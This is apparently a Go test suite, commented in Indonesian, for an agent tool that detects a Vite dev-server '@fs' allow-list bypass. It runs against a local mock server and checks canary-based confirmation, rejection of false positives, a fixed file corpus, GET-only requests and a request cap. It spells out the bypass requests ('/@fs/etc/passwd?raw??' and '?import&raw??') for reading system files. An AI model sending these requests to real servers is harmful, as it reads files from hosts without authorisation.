package tools

// Test vite_fs_bypass: fixture adalah "dev server Vite mini" di atas
// httptest yang BENAR-BENAR menerapkan gate filesystem (`@fs` menolak
// file di luar allow list dengan 403) dan hanya menyajikan isi file saat
// query bypass yang tepat dikirim. Isi file membawa canary per-run yang
// TIDAK PERNAH ada di request — server yang meng-echo payload tidak bisa
// memproduksinya.
//
// Yang dikunci: konfirmasi diferensial (403 → 200 + signature, verifikasi
// suffix kedua + baseline ulang), penolakan target patched, penolakan
// server tanpa gate (ungated), penolakan SPA shell/HTML, hit yang tidak
// tereproduksi tidak dilaporkan, determinisme 12 run, cap >= pass penuh,
// korpus file tetap (model tidak bisa memilih file), tidak ada
// kredensial/POST, dan IPv6.

import (
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"testing"

	"agent1337/internal/registry"
)

// ---------------------------------------------------------------------------
// Fixture: Vite dev server mini
// ---------------------------------------------------------------------------

type viteTestConfig struct {
	patched   bool // suffix diabaikan: selalu 403 (versi fixed)
	ungated   bool // baseline langsung menyajikan file (tidak ada gate)
	spaShell  bool // semua request → 200 index.html
	flakyOnce bool // bypass hanya berhasil pada request pertama per file
	noMarker  bool // 403 tanpa pesan khas Vite
	wrongFile bool // bypass mengembalikan modul valid tetapi isi file lain
	denyLeak  bool // "isi file" memuat penanda penolakan Vite
}

type viteTestReq struct {
	method  string
	path    string
	query   string
	cookies []string
}

type viteTestState struct {
	mu       sync.Mutex
	requests []viteTestReq
	seen     map[string]int // per path: jumlah bypass yang sudah dilayani
}

func viteTestHandler(cfg viteTestConfig, st *viteTestState, canary string) http.Handler {
	// Isi file "sistem" dengan canary per-run. Signature yang diperiksa
	// tool harus tetap terpenuhi.
	files := map[string]string{
		"/etc/passwd": "root:x:0:0:" + canary + ":/root:/bin/bash\n" +
			"daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n",
		"/etc/os-release": "NAME=\"Agent1337\"\nPRETTY_NAME=\"Agent1337 " + canary + "\"\n",
		"/etc/hosts":      "127.0.0.1 localhost " + canary + "\n::1 localhost\n",
		"/etc/hostname":   canary + ".agent1337.test\n",
	}
	denyPage := `<html><body><h1>403 Restricted</h1><p>The request url ` +
		`is outside of Vite serving allow list.</p></body></html>`

	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		var cookies []string
		for _, c := range r.Cookies() {
			cookies = append(cookies, c.Name+"="+c.Value)
		}
		st.mu.Lock()
		st.requests = append(st.requests, viteTestReq{
			method: r.Method, path: r.URL.Path, query: r.URL.RawQuery, cookies: cookies,
		})
		st.mu.Unlock()

		if cfg.spaShell {
			w.Header().Set("Content-Type", "text/html")
			fmt.Fprint(w, `<html><body><div id="root">app shell</div><script type="module" src="/src/main.js"></script></body></html>`)
			return
		}

		file, ok := strings.CutPrefix(r.URL.Path, "/@fs")
		content, known := files[file]
		if !ok || !known {
			http.NotFound(w, r)
			return
		}

		bypass := r.URL.RawQuery == "raw??" || r.URL.RawQuery == "import&raw??"
		if bypass && cfg.flakyOnce {
			st.mu.Lock()
			if st.seen == nil {
				st.seen = map[string]int{}
			}
			st.seen[file]++
			bypass = st.seen[file] == 1
			st.mu.Unlock()
		}

		if !bypass && !cfg.ungated {
			if cfg.noMarker {
				w.WriteHeader(http.StatusForbidden)
				fmt.Fprint(w, "forbidden")
				return
			}
			w.WriteHeader(http.StatusForbidden)
			fmt.Fprint(w, denyPage)
			return
		}
		if bypass && cfg.patched {
			w.WriteHeader(http.StatusForbidden)
			fmt.Fprint(w, denyPage)
			return
		}

		switch {
		case cfg.wrongFile:
			content = "totally different content, no signature here"
		case cfg.denyLeak:
			content = content + "\nThe request url is outside of Vite serving allow list."
		}
		w.Header().Set("Content-Type", "application/javascript")
		fmt.Fprintf(w, "export default %s\n//# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozfQ==\n",
			strconv.Quote(content))
	})
}

// viteTestRun menjalankan tool terhadap fixture. Canary dikembalikan
// supaya test bisa membuktikan bahwa yang terbaca adalah ISI FILE
// (canary tidak pernah dikirim di request).
func viteTestRun(t *testing.T, cfg viteTestConfig) (registry.Output, *viteTestState, *collectEmitter, string, string) {
	t.Helper()
	canary := exploitToken()
	st := &viteTestState{}
	srv := httptest.NewServer(viteTestHandler(cfg, st, canary))
	t.Cleanup(srv.Close)
	out, dir, em := exploitRun(t, ViteFSBypass(), map[string]any{
		"targets": []string{srv.URL}, "timeout_ms": int64(5000),
	})
	return out, st, em, dir, canary
}

// ---------------------------------------------------------------------------
// Konfirmasi
// ---------------------------------------------------------------------------

func TestViteConfirmed(t *testing.T) {
	out, st, em, dir, canary := viteTestRun(t, viteTestConfig{})

	if em.counter["confirmed"] != 1 {
		t.Fatalf("confirmed = %d, ingin 1 (counter=%v)", em.counter["confirmed"], em.counter)
	}
	if em.counter["file_read"] != 1 {
		t.Fatalf("file_read = %d, ingin 1", em.counter["file_read"])
	}

	var confirmed, read registry.Row
	for _, r := range em.rows {
		switch r.State {
		case "confirmed":
			confirmed = r
		case "file_read":
			read = r
		}
	}
	if confirmed.State == "" || read.State == "" {
		t.Fatalf("rows tidak lengkap: %+v", em.rows)
	}
	if !strings.Contains(confirmed.Detail, "/etc/passwd") || !strings.Contains(confirmed.Detail, "403") {
		t.Fatalf("detail konfirmasi tidak informatif: %q", confirmed.Detail)
	}
	// Canary hanya ada di ISI FILE, bukan di request — bukti pembacaan
	// yang sebenarnya, bukan echo.
	if !strings.Contains(read.Detail, canary) {
		t.Fatalf("isi file tidak memuat canary per-run: %q", read.Detail)
	}
	if !strings.Contains(read.Detail, "root:x:0:0:") {
		t.Fatalf("isi file tidak memuat signature passwd: %q", read.Detail)
	}

	if len(out.Artifacts) != 1 {
		t.Fatalf("artifact = %d, ingin 1", len(out.Artifacts))
	}
	line := readFileString(t, filepath.Join(dir, "vite_fs_bypass.jsonl"))
	if !strings.Contains(line, `"state":"confirmed"`) || !strings.Contains(line, `"file":"/etc/passwd"`) {
		t.Fatalf("jsonl tidak memuat hasil konfirmasi: %s", line)
	}
	if !strings.Contains(line, canary) {
		t.Fatalf("jsonl tidak memuat canary dari isi file: %s", line)
	}

	// Baseline tanpa suffix dan bypass dengan suffix harus sama-sama
	// terlihat di trafik.
	sawPlain, sawBypass := false, false
	for _, r := range st.requests {
		if r.path == "/@fs/etc/passwd" && r.query == "" {
			sawPlain = true
		}
		if r.path == "/@fs/etc/passwd" && (r.query == "raw??" || r.query == "import&raw??") {
			sawBypass = true
		}
	}
	if !sawPlain || !sawBypass {
		t.Fatalf("trafik baseline/bypass tidak lengkap: %+v", st.requests)
	}
}

func TestVitePatchedRejected(t *testing.T) {
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{patched: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("target patched dilaporkan confirmed (counter=%v)", em.counter)
	}
	if len(em.rows) != 0 {
		t.Fatalf("target patched menghasilkan rows: %+v", em.rows)
	}
}

func TestViteUngatedNotClaimed(t *testing.T) {
	// Tidak ada gate filesystem: bukan CVE ini.
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{ungated: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("server tanpa gate dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["ungated"] == 0 {
		t.Fatalf("ungated tidak dihitung (counter=%v)", em.counter)
	}
}

func TestViteSPAShellNotConfirmed(t *testing.T) {
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{spaShell: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("SPA shell dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["protected_paths"] != 0 {
		t.Fatalf("protected_paths = %d, ingin 0", em.counter["protected_paths"])
	}
}

func TestViteWrongFileContentRejected(t *testing.T) {
	// Modul JS valid, 200, tetapi isinya bukan file yang diminta: signature
	// harus menolak (kalau tidak, server yang menyajikan konten generik
	// akan dianggap membocorkan file).
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{wrongFile: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("isi file yang salah dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestViteDenyMarkerBeatsSignature(t *testing.T) {
	// Konten yang memuat signature TETAPI juga penanda penolakan Vite
	// bukan bukti pembacaan: marker diperiksa lebih dulu.
	body := `export default "root:x:0:0:root:/root:/bin/bash\n` +
		`The request url is outside of Vite serving allow list."`
	if _, ok := viteFileContent(body, viteFiles[0]); ok {
		t.Fatal("body ber-marker diterima meski memuat signature")
	}
}

func TestViteDenyLeakRejected(t *testing.T) {
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{denyLeak: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("halaman penolakan ber-signature dilaporkan confirmed (counter=%v)", em.counter)
	}
}

func TestViteFlakyHitNotConfirmed(t *testing.T) {
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{flakyOnce: true})
	if em.counter["confirmed"] != 0 {
		t.Fatalf("hit yang tidak tereproduksi dilaporkan confirmed (counter=%v)", em.counter)
	}
	if em.counter["unverified_hits"] == 0 {
		t.Fatalf("unverified_hits tidak dihitung (counter=%v)", em.counter)
	}
}

func TestViteStatus403WithoutMarkerStillConfirms(t *testing.T) {
	// 403 adalah sinyal gate; pesan khas Vite hanya indikator tambahan.
	_, _, em, _, _ := viteTestRun(t, viteTestConfig{noMarker: true})
	if em.counter["confirmed"] != 1 {
		t.Fatalf("403 tanpa marker tidak dikonfirmasi (counter=%v)", em.counter)
	}
}

// ---------------------------------------------------------------------------
// Determinisme, cap, korpus
// ---------------------------------------------------------------------------

func TestViteDeterministicAcrossRuns(t *testing.T) {
	type sig struct {
		state string
		file  string
		rows  int
	}
	var first sig
	for i := 0; i < 12; i++ {
		_, _, em, _, _ := viteTestRun(t, viteTestConfig{})
		var confirmed registry.Row
		for _, r := range em.rows {
			if r.State == "confirmed" {
				confirmed = r
			}
		}
		got := sig{
			state: fmt.Sprint(em.counter["confirmed"]),
			file:  confirmed.Detail,
			rows:  len(em.rows),
		}
		if i == 0 {
			first = got
			continue
		}
		if got.state != first.state || got.rows != first.rows || got.file != first.file {
			t.Fatalf("run %d tidak deterministik:\n got=%+v\nwant=%+v", i, got, first)
		}
	}
}

func TestViteCapCoversFullPass(t *testing.T) {
	// Pass penuh tanpa hit: per file baseline + tiap suffix.
	want := len(viteFiles) * (1 + len(viteBypassSuffixes))
	if viteMaxReqPerTarget < want {
		t.Fatalf("cap %d < biaya pass penuh %d", viteMaxReqPerTarget, want)
	}
}

func TestViteRespectsCap(t *testing.T) {
	_, st, _, _, _ := viteTestRun(t, viteTestConfig{flakyOnce: true})
	if len(st.requests) > viteMaxReqPerTarget {
		t.Fatalf("request = %d melebihi cap %d", len(st.requests), viteMaxReqPerTarget)
	}
}

func TestViteOnlyFixedCorpus(t *testing.T) {
	// Model tidak punya jalur memilih file: semua path harus berasal dari
	// korpus tetap, tidak pernah .env / kunci / file aplikasi.
	allowed := map[string]bool{}
	for _, f := range viteFiles {
		allowed["/@fs"+f.path] = true
	}
	_, st, _, _, _ := viteTestRun(t, viteTestConfig{})
	if len(st.requests) == 0 {
		t.Fatal("tidak ada request")
	}
	for _, r := range st.requests {
		if !allowed[r.path] {
			t.Fatalf("path di luar korpus tetap diminta: %q", r.path)
		}
	}
}

// ---------------------------------------------------------------------------
// Keamanan perilaku
// ---------------------------------------------------------------------------

func TestViteDoesNotSendCredentialsOrWrite(t *testing.T) {
	_, st, _, _, _ := viteTestRun(t, viteTestConfig{})
	for _, r := range st.requests {
		if r.method != http.MethodGet {
			t.Fatalf("method %s terkirim — tool hanya boleh GET", r.method)
		}
		if len(r.cookies) != 0 {
			t.Fatalf("cookie terkirim: %v", r.cookies)
		}
	}
}

func TestViteMissingTarget(t *testing.T) {
	_, err := ViteFSBypass().Run(testCtx(), registry.Input{
		Params: map[string]any{"targets": []string{}}, Workdir: t.TempDir(),
	}, nopEmitter{})
	if err == nil {
		t.Fatal("targets kosong harus error")
	}
}

func TestViteIPv6Target(t *testing.T) {
	canary := exploitToken()
	l := startV6Server(t, viteTestHandler(viteTestConfig{}, &viteTestState{}, canary))
	_, port, err := net.SplitHostPort(l.Addr().String())
	if err != nil {
		t.Fatalf("split: %v", err)
	}
	_, _, em := exploitRun(t, ViteFSBypass(), map[string]any{
		"targets": []string{"http://[::1]:" + port},
	})
	if em.counter["confirmed"] != 1 {
		t.Fatalf("IPv6 tidak dikonfirmasi (counter=%v)", em.counter)
	}
}

// ---------------------------------------------------------------------------
// Parser / helper
// ---------------------------------------------------------------------------

func TestViteRawContent(t *testing.T) {
	cases := []struct {
		body string
		want string
		ok   bool
	}{
		{`export default "hello\nworld"`, "hello\nworld", true},
		{`export default "a\"b\\c"`, `a"b\c`, true},
		{`export default "tab\there"`, "tab\there", true},
		{`export default "uni\u0041"`, "uniA", true},
		{`export default "unterminated`, "", false},
		{`export default 42`, "", false},
		{`<html><body>not found</body></html>`, "", false},
		{`<!DOCTYPE html><p>spa</p>`, "", false},
		{`root:x:0:0:root:/root:/bin/bash`, "root:x:0:0:root:/root:/bin/bash", true},
		{``, "", true},
	}
	for _, c := range cases {
		got, ok := viteRawContent(c.body)
		if ok != c.ok || (ok && got != c.want) {
			t.Fatalf("%q → (%q,%v), ingin (%q,%v)", c.body, got, ok, c.want, c.ok)
		}
	}
}

func TestViteFileContentRejectsDenyPage(t *testing.T) {
	body := `export default "<html>outside of Vite serving allow list</html>"`
	if _, ok := viteFileContent(body, viteFiles[0]); ok {
		t.Fatal("halaman penolakan diterima sebagai isi file")
	}
}

func TestViteFileSignatures(t *testing.T) {
	// Signature harus menolak halaman error/HTML umum.
	for _, junk := range []string{
		"", "not found", "<html>error</html>", "404 page not found",
		`{"error":"forbidden"}`, "Forbidden",
	} {
		for _, f := range viteFiles {
			if f.sig(junk) {
				t.Fatalf("%s: junk %q lolos signature", f.label, junk)
			}
		}
	}
	// Dan menerima isi yang sah.
	valid := map[string]string{
		"passwd":     "root:x:0:0:root:/root:/bin/bash",
		"os-release": "PRETTY_NAME=\"Debian\"\n",
		"hosts":      "127.0.0.1 localhost",
		"hostname":   "web01.example.test\n",
	}
	for _, f := range viteFiles {
		if !f.sig(valid[f.label]) {
			t.Fatalf("%s: isi sah ditolak", f.label)
		}
	}
}

func TestViteOrigin(t *testing.T) {
	cases := map[string]string{
		"https://h.example":        "https://h.example",
		"https://h.example/app/":   "https://h.example",
		"http://[::1]:5173/x":      "http://[::1]:5173",
		"HTTPS://h.example:8443/y": "https://h.example:8443",
	}
	for in, want := range cases {
		got, err := viteOrigin(in)
		if err != nil {
			t.Fatalf("%q: %v", in, err)
		}
		if got != want {
			t.Fatalf("%q → %q, ingin %q", in, got, want)
		}
	}
	for _, bad := range []string{"not a url", "ftp://h.example", "file:///etc/passwd", ""} {
		if _, err := viteOrigin(bad); err == nil {
			t.Fatalf("%q diterima — hanya http/https dengan host", bad)
		}
	}
}

func TestViteSuffixCorpus(t *testing.T) {
	if len(viteBypassSuffixes) != 2 {
		t.Fatalf("suffix = %d, ingin 2", len(viteBypassSuffixes))
	}
	for _, s := range viteBypassSuffixes {
		if !strings.HasPrefix(s, "?") {
			t.Fatalf("suffix %q tidak diawali '?'", s)
		}
	}
	if viteBypassSuffixes[0] == viteBypassSuffixes[1] {
		t.Fatal("dua suffix identik — verifikasi tidak independen")
	}
}

func TestVitePreviewTruncated(t *testing.T) {
	long := strings.Repeat("A", viteMaxContentBytes)
	got := vitePreview(long)
	if len(got) > vitePreviewLen {
		t.Fatalf("preview %d > %d", len(got), vitePreviewLen)
	}
}
